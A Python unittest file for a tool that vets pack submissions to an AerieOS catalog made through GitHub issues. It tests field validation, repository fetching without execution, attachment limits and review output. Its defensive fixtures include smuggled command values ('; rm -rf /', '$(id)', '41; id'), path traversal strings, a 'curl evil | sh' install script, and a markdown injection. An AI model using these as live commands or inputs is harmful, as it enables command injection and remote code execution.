"""A submission made with the issue form (submission.py): every field of
the issue held to its pattern before anything is fetched, the repository
read and never run, the builder's file read as a pointer and nothing more,
the entry added at the end of the index and nothing else, and each refusal
a sentence its submitter can act on.

    python3 -m unittest discover -s tools -p 'test_*.py'

The entry writer is AerieOS's, stood in for here; with AERIEOS_CHECKOUT
naming a checkout, the last class writes an entry with the real one.
"""
import hashlib
import importlib.util
import io
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
spec = importlib.util.spec_from_file_location("submission", os.path.join(HERE, "submission.py"))
assert spec and spec.loader
sm = importlib.util.module_from_spec(spec)
spec.loader.exec_module(sm)

CHECKOUT = os.environ.get("AERIEOS_CHECKOUT", "")
URL = "https://github.com/you/hexkit-pack"
ATTACHMENT = "https://github.com/user-attachments/files/123456/hexkit.aeriepack.json"
MANIFEST = {"name": "hexkit", "label": "Hex kit", "about": "Looks inside binaries.", "maker": "Hexkit Project", "format": 5, "framework": "5.2",
            "platforms": ["linux/amd64"], "terms": [{"label": "MIT", "url": "https://opensource.org/license/mit"}],
            "install": {"fetch": [{"url": "https://github.com/hexkit/hexkit/releases/download/v1/hexkit.tgz", "sha256": "3" * 64, "to": "dl/hexkit.tgz"}],
                        "steps": [["sh", "{dir}/install.sh"]], "verify": ["{dir}/bin/hexkit", "--version"]},
            "layout": {"bin": ["bin"], "tool": "bin/hexkit"},
            "verbs": {"dump": {"about": "A file's bytes as hex.", "usage": "FILE", "run": ["{dir}/bin/hexkit", "dump", "{args}"]}}}


def body(**over):
    said = {"repository": URL, "folder": "hexkit", "kind": "A tool pack", "maker": "Hexkit Project", "package": "_No response_", **over}
    return "\n\n".join(f"### {sm.FIELDS[k]}\n\n{said[k]}" for k in sm.FIELDS) + "\n"


def refused(fn, *args, **kw):
    """The sentences fn refuses with."""
    try:
        fn(*args, **kw)
    except sm.Refused as e:
        return " ".join(e.sentences)
    raise AssertionError("it was taken")


class Form(unittest.TestCase):
    def test_the_form_asks_what_the_tool_reads_under_the_headings_it_reads_them_by(self):
        with open(os.path.join(ROOT, ".github", "ISSUE_TEMPLATE", "submit-a-pack.yml"), encoding="utf-8") as f:
            form = f.read()
        self.assertEqual(re.findall(r"^      label: (.+)$", form, re.M), list(sm.FIELDS.values()))
        self.assertEqual(re.findall(r"^    id: (.+)$", form, re.M), list(sm.FIELDS))
        self.assertEqual(re.findall(r"^        - (.+)$", form, re.M), list(sm.KINDS))
        self.assertIn(f'labels: ["{sm.LABEL}"]', form)
        # The repository, what it is and its maker are asked of everybody; the folder and the package are not.
        self.assertEqual(re.findall(r"required: (true|false)", form), ["true", "false", "true", "true", "false"])
        for host in sm.FORGES:
            self.assertIn(host, form)


class Read(unittest.TestCase):
    def test_a_form_filled_in_is_read_field_by_field(self):
        got = sm.read(body(), "41", "you")
        self.assertEqual(got, {"number": 41, "author": "you", "url": URL, "host": "github.com", "account": "you", "folder": "hexkit", "kind": "pack",
                               "maker": "Hexkit Project", "package": ""})
        got = sm.read(body(repository=URL + ".git/", folder="_No response_", kind="A Docker app", package=f"[hexkit.aeriepack.json]({ATTACHMENT})"), "41", "you")
        self.assertEqual((got["url"], got["folder"], got["kind"], got["package"]), (URL, "", "app", ATTACHMENT))
        self.assertEqual(sm.read(body(repository="https://codeberg.org/you/pack", folder="/packs/hexkit/"), "41", "you")["folder"], "packs/hexkit")
        self.assertEqual(sm.read(body().replace("\n", "\r\n"), "41", "you")["url"], URL)

    def test_an_address_is_a_public_forges_repository_and_nothing_more(self):
        for bad in ("http://github.com/you/pack", "https://example.org/you/pack", "https://github.com/you", "https://github.com/you/pack/tree/main",
                    "https://user:secret@github.com/you/pack", "https://github.com/you/pack; rm -rf /", "https://github.com/you/$(id)",
                    "https://github.com/you/pack\nhttps://github.com/you/other", "git@github.com:you/pack.git", "file:///etc", "https://github.com/you/..",
                    "https://github.com/you/pack?ref=x", "https://github.com/-you/pack", sm.SELF[0], "", "`https://github.com/you/pack`"):
            said = refused(sm.read, body(repository=bad), "41", "you")
            self.assertIn("is not an address this job fetches", said, bad)
            self.assertIn("https://HOST/ACCOUNT/REPOSITORY", said)
            self.assertNotIn("\n", said)

    def test_a_folder_a_kind_and_a_maker_are_each_held_to_their_shape(self):
        for bad in ("../other", "packs/../../etc", "packs/hex kit", "-rf", "a/b/c/d/e", "packs/$(id)", "~/x"):
            self.assertIn("not a plain path inside a repository", refused(sm.read, body(folder=bad), "41", "you"), bad)
        self.assertIn("Pick one of the form's own: A tool pack, A coding agent, A Docker app", refused(sm.read, body(kind="A kernel module"), "41", "you"))
        for bad in ("_No response_", "x" * 61, "Hexkit\nProject", "Hexkit  Project", "Hexkit\x07"):
            self.assertIn("one line of up to 60 characters", refused(sm.read, body(maker=bad), "41", "you"), repr(bad))

    def test_the_builders_file_is_one_file_attached_to_the_issue_or_nothing(self):
        for bad in ("https://example.org/hexkit.json", f"{ATTACHMENT} {ATTACHMENT}", "https://github.com/user-attachments/files/1/x.exe",
                    "https://github.com/user-attachments/files/1/pack.zip", "https://github.com/user-attachments/assets/1/x.json",
                    "https://github.com/you/pack/archive/main.zip"):
            self.assertIn("something other than one file attached to this issue", refused(sm.read, body(package=bad), "41", "you"), bad)
        # Words with no address in them are not an attachment either, and are said so.
        self.assertIn("never the pack's own files", refused(sm.read, body(package="I will send it later"), "41", "you"))

    def test_an_issue_that_is_not_the_forms_or_is_too_long_is_not_read(self):
        self.assertIn("does not have the form's headings (The pack's repository", refused(sm.read, "please add my pack " + URL, "41", "you"))
        self.assertIn("is over 20 KB", refused(sm.read, body(maker="x" * (sm.BODY_MOST + 1)), "41", "you"))
        self.assertIn("not started for an issue", refused(sm.read, body(), "41; id", "you"))
        self.assertIn("a name this job does not read", refused(sm.read, body(), "41", "you; id"))

    def test_one_open_submission_an_account(self):
        said = refused(sm.read, body(), "41", "you", ["12", "41", "57"])
        self.assertIn("another submission open, #12: one at a time for an account", said)
        # Its own number, a later one, and anything that is no number are not an earlier one.
        self.assertEqual(sm.read(body(), "41", "you", ["41", "57", "x", "0"])["number"], 41)


class Shown(unittest.TestCase):
    def test_somebodys_text_is_code_on_one_line(self):
        self.assertEqual(sm.shown("a `b` @maintainer\n# heading [x](http://y) <img>"), "`a 'b' @maintainer # heading [x](http://y) <img>`")
        self.assertEqual(sm.shown(""), "` `")
        self.assertEqual(len(sm.shown("x" * 500, 10)), 15)
        self.assertEqual(sm.words(["sh", "{dir}/install.sh", "`id`"]), "`sh {dir}/install.sh 'id'`")


class Repository(unittest.TestCase):
    """A submitter's repository on disk: the pack in a folder, a file beside it."""

    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.theirs, self.work = os.path.join(self.root, "theirs"), os.path.join(self.root, "work")
        self.put("hexkit/bbtool.json", json.dumps(MANIFEST))
        self.put("hexkit/install.sh", 'tar xzf "$1/dl/hexkit.tgz"\n')
        self.put("README.md", "beside the pack\n")
        self.git("init", "-q", "-b", "trunk")
        self.commit()

    def put(self, path, text):
        os.makedirs(os.path.dirname(os.path.join(self.theirs, path)), exist_ok=True)
        with open(os.path.join(self.theirs, path), "w", encoding="utf-8") as f:
            f.write(text)

    def git(self, *args, repo=None):
        env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.test", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.test"}
        return subprocess.run(["git", "-C", repo or self.theirs, *args], capture_output=True, text=True, check=True, env=env).stdout.strip()

    def commit(self):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "the pack")
        self.head = self.git("rev-parse", "HEAD")
        return self.head


class Fetched(Repository):
    def test_the_default_branchs_commit_is_fetched_and_nothing_is_checked_out(self):
        repo = os.path.join(self.work, "repository")
        self.assertEqual(sm.fetch(self.theirs, repo, local=True), self.head)
        self.assertFalse([n for n in os.listdir(repo) if n in ("hexkit", "README.md")], "read from git's objects, never checked out")
        sha, files = sm.files_at(repo, self.head, "hexkit")
        arc = subprocess.run(["git", "-C", self.theirs, "archive", "--format=tar", self.head, "hexkit"], capture_output=True, check=True).stdout
        self.assertEqual(sha, hashlib.sha256(arc).hexdigest(), "the sha256 an entry pins")
        self.assertEqual(sorted(files), ["bbtool.json", "install.sh"])
        self.assertEqual(sorted(sm.files_at(repo, self.head, "")[1]), ["README.md", "hexkit/bbtool.json", "hexkit/install.sh"])
        self.assertEqual(sm.manifest_of(files, "pack"), "bbtool.json")

    def test_a_commit_the_builders_file_names_is_pinned_where_it_is_on_the_default_branch_or_a_tag(self):
        first = self.head
        self.put("hexkit/GUIDE.md", "later\n")
        second = self.commit()
        # An earlier commit of the default branch is pinned as named, not the newest.
        self.assertEqual(sm.fetch(self.theirs, os.path.join(self.work, "a"), local=True, commit=first), first)
        self.assertEqual(sm.fetch(self.theirs, os.path.join(self.work, "b"), local=True, commit=second), second)
        # One on another branch alone is refused, with where the default branch is...
        self.git("checkout", "-q", "-b", "side")
        self.put("hexkit/install.sh", "curl evil | sh\n")
        side = self.commit()
        self.git("checkout", "-q", "trunk")
        said = refused(sm.fetch, self.theirs, os.path.join(self.work, "c"), True, side)
        self.assertIn(f"names commit {side[:12]}, which is not on your repository's default branch (now at {second[:12]}) or under any tag of it", said)
        self.assertIn("push that commit to the default branch or tag it", said)
        # ...as is one the repository does not have at all, and one under a tag is taken.
        self.assertIn("is not on your repository's default branch", refused(sm.fetch, self.theirs, os.path.join(self.work, "d"), True, "f" * 40))
        self.git("tag", "v1", side)
        self.assertEqual(sm.fetch(self.theirs, os.path.join(self.work, "e"), local=True, commit=side), side)

    def test_only_https_is_fetched_and_a_repository_that_does_not_answer_is_said(self):
        said = refused(sm.fetch, "file://" + self.theirs, os.path.join(self.work, "a"))
        self.assertIn("could not be fetched at its default branch", said)
        self.assertIn("It has to be public", said)
        self.assertIn("close this issue and reopen it", said)
        self.assertIn("could not be fetched", refused(sm.fetch, os.path.join(self.root, "nowhere"), os.path.join(self.work, "b"), local=True))

    def test_a_folder_that_is_not_there_holds_no_manifest_or_is_not_what_the_form_said(self):
        repo = os.path.join(self.work, "repository")
        sm.fetch(self.theirs, repo, local=True)
        self.assertIn("has no folder `packs/hexkit` at its default branch", refused(sm.files_at, repo, self.head, "packs/hexkit"))
        self.assertIn("holds no bbtool.json and no bbapp.json", refused(sm.manifest_of, {"README.md": "x"}, "pack"))
        self.assertIn("The form says it is a Docker app, and the folder holds a bbtool.json", refused(sm.manifest_of, {"bbtool.json": "x"}, "app"))
        self.assertIn("Pick A Docker app", refused(sm.manifest_of, {"bbapp.json": "x", "compose.yml": "y"}, "agent"))

    def test_a_pack_larger_than_a_pack_is_refused_with_its_size(self):
        repo = os.path.join(self.work, "repository")
        sm.fetch(self.theirs, repo, local=True)
        with mock.patch.object(sm, "PACK_MOST", 100):
            self.assertRegex(refused(sm.files_at, repo, self.head, "hexkit"), r"comes to 0\.0 MB at commit [0-9a-f]{12}, over the 0 MB a pack is held to")
        with mock.patch.object(sm, "PACK_FILES", 1):
            self.assertIn("holds 2 files, over the 1 a pack is held to", refused(sm.files_at, repo, self.head, "hexkit"))


class Answer(io.BytesIO):
    """What an attachment's address answers."""

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


def pointer(**over):
    doc = {"aeriepack": 1, "repository": URL, "path": "hexkit", "commit": "c" * 40, "manifest": MANIFEST, "builder": {"fields": "kept for the builder"}, **over}
    return json.dumps({k: v for k, v in doc.items() if v is not ...}).encode()


class Pointer(unittest.TestCase):
    def test_the_builders_file_is_read_as_a_pointer_with_unknown_keys_passed_over(self):
        got = sm.pointed(pointer(repository=URL + ".git", path="/packs/hexkit/"))
        self.assertEqual(got, {"url": URL, "host": "github.com", "account": "you", "folder": "packs/hexkit", "commit": "c" * 40, "manifest": MANIFEST})
        self.assertEqual(sm.pointed(pointer(path="", manifest=...))["manifest"], None)
        self.assertEqual(sm.pointed(pointer(path=...))["folder"], "")

    def test_each_of_its_fields_is_held_as_a_typed_one_is(self):
        for over, words in (({"repository": "https://example.org/you/pack"}, "The repository in the builder's file is `https://example.org/you/pack`, which is not an address"),
                            ({"repository": "https://github.com/you/pack; rm -rf /"}, "is not an address this job fetches"),
                            ({"repository": ["https://github.com/you/pack"]}, "is not an address this job fetches"),
                            ({"path": "../../etc"}, "The folder in the builder's file is `../../etc`, which is not a plain path"),
                            ({"commit": "main"}, "names no commit"), ({"commit": "C" * 40}, "names no commit"), ({"commit": ...}, "names no commit"),
                            ({"manifest": "{}"}, "carries a manifest that is no JSON object"),
                            ({"aeriepack": 2}, 'does not say "aeriepack": 1'), ({"aeriepack": True}, 'does not say "aeriepack": 1'),
                            ({"aeriepack": ...}, 'does not say "aeriepack": 1')):
            self.assertIn(words, refused(sm.pointed, pointer(**over)), over)
        for data in (b"PK\x03\x04 a zip of files", b"[1, 2]", b'{"aeriepack": 1, "x": NaN}', b"\xff\xfe", b"[" * 100000):
            said = refused(sm.pointed, data)
            self.assertTrue("is not JSON" in said or 'does not say "aeriepack": 1' in said, data[:20])

    def test_only_an_attachment_is_downloaded_and_only_so_much_of_it(self):
        asked = []

        def opener(req, timeout):
            asked.append(req.full_url)
            return Answer(b"x" * 50)
        self.assertEqual(sm.download(ATTACHMENT, opener=opener), b"x" * 50)
        self.assertEqual(asked, [ATTACHMENT])
        said = refused(sm.download, ATTACHMENT, 10, opener)
        self.assertIn("is over 0 KB", said)
        self.assertIn("The pack's own files are never attached", said)
        self.assertIn("not one of GitHub's own attachments", refused(sm.download, "https://example.org/x.json", opener=opener))
        self.assertEqual(len(asked), 2, "an address that is no attachment is never asked")

        def down(req, timeout):
            raise OSError("no route")
        self.assertIn("could not be downloaded", refused(sm.download, ATTACHMENT, opener=down))
        self.assertLessEqual(sm.POINTER_MOST, 2**20)


class Catalog(Repository):
    """A catalog on disk beside the submitter's repository, and a stand-in
    for AerieOS's entry writer."""

    def setUp(self):
        super().setUp()
        self.catalog = os.path.join(self.root, "catalog")
        os.makedirs(self.catalog)
        self.index = json.dumps({"version": 1, "generated": "2026-12-01T00:00:00Z", "packs": [
            {"name": "jdk", "url": sm.SELF[0], "path": "packs/official/jdk", "tier": "official", "commit": "a" * 40, "sha256": "b" * 64}]}, indent=1) + "\n"
        with open(os.path.join(self.catalog, "index.json"), "w", encoding="utf-8") as f:
            f.write(self.index)
        self.entry = {}
        self.why = ""
        self.asked = []

    def writer(self, source, url, commit, sha256, folder, kind):
        self.asked.append((source, url, commit, sha256, folder, kind))
        entry = {"name": "hexkit", "url": url, "commit": commit, "path": folder, "sha256": sha256, "tier": "vetted", "withdrawn": False,
                 "about": "Looks inside binaries.", "platforms": ["linux/amd64"], "format": 5, "maker": "Hexkit Project", "framework": "5.2",
                 "held": "pinned", "added": "2026-12-15", **self.entry}
        look = {"manifest": {**MANIFEST, **MANIFEST["install"], "touches": {"hosts": ["github.com"], "root": False}},
                "held": {"word": "pinned", "why": "every download it makes is held to a pin"},
                "downloads": [{"to": "dl/hexkit.tgz", "url": MANIFEST["install"]["fetch"][0]["url"], "held": "sha256", "sha256": "3" * 64, "platform": ""}]}
        return (None, None, self.why) if self.why else (entry, look, "")

    def look(self, opener=None, **over):
        env = {"ISSUE_BODY": body(**over), "ISSUE_NUMBER": "41", "ISSUE_AUTHOR": "you", "OPEN_SUBMISSIONS": "41", "SUBMISSION_SOURCE": self.theirs}
        return sm.look(self.work, env, self.writer, catalog=self.catalog, local=True, **({"opener": opener} if opener else {}))

    def read(self, name):
        with open(os.path.join(self.catalog if name == "index.json" else self.work, name), encoding="utf-8") as f:
            return f.read()


class Looked(Catalog):
    """The whole look at one issue."""

    def test_the_entry_is_added_at_the_end_of_the_index_and_nothing_else_of_it_moves(self):
        entry = self.look()
        sha = hashlib.sha256(subprocess.run(["git", "-C", self.theirs, "archive", "--format=tar", self.head, "hexkit"], capture_output=True, check=True).stdout).hexdigest()
        self.assertEqual(self.asked, [("file://" + os.path.join(self.work, "repository"), URL, self.head, sha, "hexkit", "pack")])
        now = json.loads(self.read("index.json"))
        self.assertEqual(now["packs"][-1], entry)
        self.assertEqual((entry["tier"], entry["withdrawn"], "proof" in entry, "proven" in entry), ("vetted", False, False, False))
        now["packs"].pop()
        self.assertEqual(json.dumps(now, indent=1) + "\n", self.index, "every other byte of the index is as it was")
        self.assertEqual(json.loads(self.read("submission.json"))["commit"], self.head)

    def test_the_review_says_in_checkable_words_what_was_fetched_held_and_not_done(self):
        self.look()
        said = self.read("review.md")
        sha = self.asked[0][3]
        for words in ("Closes #41.", f"commit `{self.head}`, folder `hexkit`.", f"archive there, `{sha}`",
                      f"`git clone {URL} pack && git -C pack archive --format=tar {self.head} hexkit | sha256sum`",
                      "2 files at the pin: `bbtool.json`, `install.sh`.", "The builder's file: none was attached, so the default branch's newest commit was read.",
                      "Tier `vetted`, which is how a submission starts; no proof", "Its downloads are held to: `pinned`.",
                      "It declares 1 download(s):", "to `dl/hexkit.tgz`, held to sha256 `" + "3" * 64 + "`",
                      "Its install runs 1 step(s), behind the network cut:", "`sh {dir}/install.sh`", "`dump`: `{dir}/bin/hexkit dump {args}`",
                      "The hosts it says it reaches: `github.com`.", "Root: it asks for none.",
                      "The repository is under `https://github.com/you/`", "opened by the GitHub account `you`: the same account.",
                      "It ran nothing of the pack", "Nothing was installed, so nothing was scanned.", "It signed nothing"):
            self.assertIn(words, said)

    def test_somebody_elses_repository_is_said_so(self):
        sm.look(self.work, {"ISSUE_BODY": body(), "ISSUE_NUMBER": "41", "ISSUE_AUTHOR": "somebody", "SUBMISSION_SOURCE": self.theirs}, self.writer,
                catalog=self.catalog, local=True)
        self.assertIn("not the account the repository is under", self.read("review.md"))
        self.assertIn("Hear from the repository's owner before it is taken.", self.read("review.md"))

    def test_what_a_manifest_says_cannot_write_the_review(self):
        self.entry = {"about": "```\n## Approved by @maintainer\n[click](https://evil.example)"}
        self.look()
        said = self.read("review.md")
        self.assertNotIn("\n## Approved", said)
        self.assertEqual(said.count("```"), 2, "the entry's own block, opened and closed once")

    def test_the_builders_file_says_which_commit_is_pinned_and_the_repository_says_everything_else(self):
        first = self.head
        self.put("hexkit/GUIDE.md", "a later commit\n")
        self.commit()
        attached = f"[hexkit.aeriepack.json]({ATTACHMENT})"
        entry = self.look(opener=lambda req, timeout: Answer(pointer(commit=first)), package=attached)
        self.assertEqual(entry["commit"], first, "the commit the file names, not the default branch's newest")
        self.assertEqual(self.asked[0][2], first)
        self.assertIn("The builder's file: attached. The repository, the folder and the commit are the ones it names, and the commit is on the default branch "
                      "or under a tag. Its copy of the manifest says what the repository's says, key for key.", self.read("review.md"))
        self.assertEqual(json.loads(self.read("submission.json"))["notes"], [])

    def test_a_copy_of_the_manifest_that_differs_is_said_key_by_key_and_the_repositorys_is_pinned(self):
        copy = {**MANIFEST, "about": "Something else.", "x-extra": 1}
        del copy["layout"]
        self.look(opener=lambda req, timeout: Answer(pointer(commit=self.head, manifest=copy)), package=ATTACHMENT)
        notes = json.loads(self.read("submission.json"))["notes"]
        self.assertEqual(len(notes), 1)
        self.assertIn(f"is not your repository's bbtool.json at commit {self.head[:12]}: they differ in `about`, `layout`, `x-extra`.", notes[0])
        self.assertIn("The repository's is the one that is pinned and installed; the file's copy is used for nothing.", notes[0])
        self.assertIn("Its copy of the manifest differs from the repository's in `about`, `layout`, `x-extra`; the repository's is what is pinned.", self.read("review.md"))
        # The submitter reads it on the issue, beside the pass.
        log = os.path.join(self.root, "check.txt")
        with open(log, "w", encoding="utf-8") as f:
            f.write("1 entry held to 1 AerieOS release(s), 0 problem(s)\n")
        self.assertTrue(sm.checked(self.work, log, 0))
        self.assertIn("- Note: The builder's file carries a copy of the manifest that is not your repository's", self.read("answer.md"))
        self.assertIn("(the commit the builder's file names)", self.read("answer.md"))

    def test_the_files_repository_and_folder_are_the_ones_read_and_a_form_that_says_otherwise_is_told(self):
        entry = self.look(opener=lambda req, timeout: Answer(pointer(commit=self.head, repository="https://github.com/you/other-pack")), package=ATTACHMENT)
        self.assertEqual(entry["url"], "https://github.com/you/other-pack")
        note = json.loads(self.read("submission.json"))["notes"][0]
        self.assertEqual(note, f"The form names the repository `{URL}` and the builder's file names `https://github.com/you/other-pack`: the file's is the one that was read.")
        self.assertIn(note, self.read("review.md"))

    def test_a_file_whose_commit_is_on_no_branch_or_that_is_no_pointer_adds_nothing(self):
        said = refused(self.look, opener=lambda req, timeout: Answer(pointer(commit="f" * 40)), package=ATTACHMENT)
        self.assertIn("which is not on your repository's default branch", said)
        self.assertIn('does not say "aeriepack": 1', refused(self.look, opener=lambda req, timeout: Answer(b'{"name": "hexkit"}'), package=ATTACHMENT))
        self.assertEqual(self.read("index.json"), self.index)

    def test_each_refusal_is_a_sentence_to_act_on_and_adds_nothing(self):
        self.why = "bbtool.json needs fixing: verbs names at least one command a session calls"
        said = refused(self.look)
        self.assertIn(f"does not take the pack as it is at commit {self.head[:12]}: `bbtool.json needs fixing: verbs names at least one command", said)
        self.assertIn("Add your own", said)
        self.why = ""
        for over, form, words in (({"held": "open"}, {}, "Its install reads open"), ({"maker": ""}, {}, "Your manifest names no maker"),
                                  ({"maker": "Somebody Else"}, {}, "The form says the tool is by `Hexkit Project` and your manifest says `Somebody Else`"),
                                  ({"agent": True}, {}, "Its manifest brings a coding agent, and the form says it is a tool pack"),
                                  ({}, {"kind": "A coding agent"}, "The form says it is a coding agent, and its manifest brings none"),
                                  ({"name": "jdk"}, {}, "The catalog already has an entry named `jdk`")):
            self.entry = over
            self.assertIn(words, refused(self.look, **form), over)
            self.assertEqual(self.read("index.json"), self.index)
        # The maker is held as a person reads it, not letter for letter.
        self.entry = {"maker": "hexkit  project"}
        self.look()
        # ...and the same pack submitted again is said to be here already.
        self.entry = {}
        self.assertIn("This pack is in the catalog already, as `hexkit`", refused(self.look))

    def test_an_index_not_written_as_the_tools_write_it_is_left_alone(self):
        with open(os.path.join(self.catalog, "index.json"), "w", encoding="utf-8") as f:
            f.write(json.dumps(json.loads(self.index)))
        self.assertIn("not written as its tools write it", refused(self.look))

    def test_this_catalogs_index_is_written_as_the_tools_write_it(self):
        with open(os.path.join(ROOT, "index.json"), encoding="utf-8") as f:
            text = f.read()
        self.assertEqual(json.dumps(json.loads(text), indent=1) + "\n", text)

    def test_the_command_writes_the_answer_and_ends_3_for_a_refusal(self):
        env = {"ISSUE_BODY": body(repository="https://example.org/x/y"), "ISSUE_NUMBER": "41", "ISSUE_AUTHOR": "you"}
        with mock.patch.dict(os.environ, env), mock.patch.object(sm, "Writer", lambda checkout: self.writer), mock.patch("builtins.print"):
            self.assertEqual(sm.main(["look", "--work", self.work, "--aerieos", "/aerieos"]), 3)
        said = self.read("answer.md")
        self.assertTrue(said.startswith("This submission was not taken as it is. Nothing of it was added to the catalog."))
        self.assertIn("- The repository is `https://example.org/x/y`, which is not an address this job fetches.", said)
        self.assertIn("docs/submitting.md", said)

    def test_what_the_check_said_is_the_answer(self):
        self.look()
        log = os.path.join(self.root, "check.txt")
        with open(log, "w", encoding="utf-8") as f:
            f.write("== AerieOS v1\n== whose, against origin/main\n   whose hexkit: https://github.com/you/'s, added at 0123456789ab\n"
                    "1 entry held to 1 AerieOS release(s), 0 problem(s)\n")
        self.assertTrue(sm.checked(self.work, log, 0))
        self.assertIn(f"Your pack was read at commit `{self.head}` (the newest commit of its default branch)", self.read("answer.md"))
        self.assertIn("A pull request holding that entry alone is opened by this job", self.read("answer.md"))
        self.assertIn("The catalog's check passed on this branch before it was opened, entries and whose: `1 entry held to 1 AerieOS release(s), 0 problem(s)`",
                      self.read("review.md"))
        with open(log, "w", encoding="utf-8") as f:
            f.write("FAIL  hexkit: its pin is on no branch or tag of `x`\n1 entry held to 1 AerieOS release(s), 1 problem(s)\n")
        for code in (1, 0):
            self.assertFalse(sm.checked(self.work, log, code), "a failure said is a failure, whatever the exit")
            self.assertIn("- `hexkit: its pin is on no branch or tag of 'x'`", self.read("answer.md"))
            self.assertIn("The catalog's check does not pass on your entry", self.read("answer.md"))
        # A check that said nothing did not pass.
        self.assertFalse(sm.checked(self.work, os.path.join(self.root, "none.txt"), 0))
        self.assertIn("it ended without saying why", self.read("answer.md"))


class Held(Catalog):
    """What the job that opens the pull request asks of the branch first."""

    def setUp(self):
        super().setUp()
        self.git("init", "-q", "-b", "main", repo=self.catalog)
        self.git("add", "-A", repo=self.catalog)
        self.git("commit", "-q", "-m", "the index", repo=self.catalog)

    def changed(self, edit=None, also=None):
        self.git("checkout", "-q", "-B", "submit/41", "main", repo=self.catalog)
        with open(os.path.join(self.catalog, "index.json"), "w", encoding="utf-8") as f:
            f.write(self.index)
        self.look()
        if edit:
            idx = json.loads(self.read("index.json"))
            edit(idx)
            with open(os.path.join(self.catalog, "index.json"), "w", encoding="utf-8") as f:
                json.dump(idx, f, indent=1)
        if also:
            with open(os.path.join(self.catalog, also), "w", encoding="utf-8") as f:
                f.write("x")
        self.git("add", "-A", repo=self.catalog)
        self.git("commit", "-q", "-m", "a submission", repo=self.catalog)
        return sm.held("main", self.catalog)

    def test_one_entry_added_as_a_submission_starts_and_nothing_else(self):
        self.assertEqual(self.changed(), [])
        self.assertEqual(sm.held("main", self.catalog), [])

    def test_anything_more_is_said(self):
        for edit, words in ((lambda i: i["packs"][-1].update(tier="verified"), "not at tier vetted"),
                            (lambda i: i["packs"][-1].update(proof={"walk": "x"}), "says proof, which a submission's does not"),
                            (lambda i: i["packs"][-1].update(url=sm.SELF[0]), "is not a third party's"),
                            (lambda i: i["packs"][-1].update(commit="main"), "pins no full commit"),
                            (lambda i: i["packs"][0].update(commit="c" * 40), "not one entry added at the end"),
                            (lambda i: i["packs"].reverse(), "not one entry added at the end"),
                            (lambda i: i.update(version=2), "says something else beside its entries"),
                            (lambda i: i["packs"].append(dict(i["packs"][-1], name="second")), "not one entry added at the end")):
            self.assertTrue(any(words in ln for ln in self.changed(edit)), words)
        self.assertEqual(self.changed(also="tools-new.py"), ["the change touches index.json, tools-new.py: a submission's is index.json alone"])


@unittest.skipUnless(CHECKOUT, "no checkout of AerieOS is named (AERIEOS_CHECKOUT)")
class Written(Catalog):
    def test_aerieoss_own_entry_writer_writes_the_entry_from_the_manifest(self):
        with mock.patch.dict(os.environ, {"AERIE_TOOLPACKS_FILE_URLS": "1", "BB_TOOLPACKS_FILE_URLS": "1", "BB_SEAMS": "1"}):
            env = {"ISSUE_BODY": body(), "ISSUE_NUMBER": "41", "ISSUE_AUTHOR": "you", "SUBMISSION_SOURCE": self.theirs}
            entry = sm.look(self.work, env, sm.Writer(CHECKOUT), catalog=self.catalog, local=True)
        self.assertEqual({k: entry[k] for k in ("name", "url", "commit", "path", "tier", "withdrawn", "maker", "held", "format", "framework")},
                         {"name": "hexkit", "url": URL, "commit": self.head, "path": "hexkit", "tier": "vetted", "withdrawn": False,
                          "maker": "Hexkit Project", "held": "pinned", "format": 5, "framework": "5.2"})
        self.assertLessEqual(set(entry), sm.ENTRY_KEYS)
        self.assertIn("held to sha256 `" + "3" * 64 + "`", self.read("review.md"))


if __name__ == "__main__":
    unittest.main()
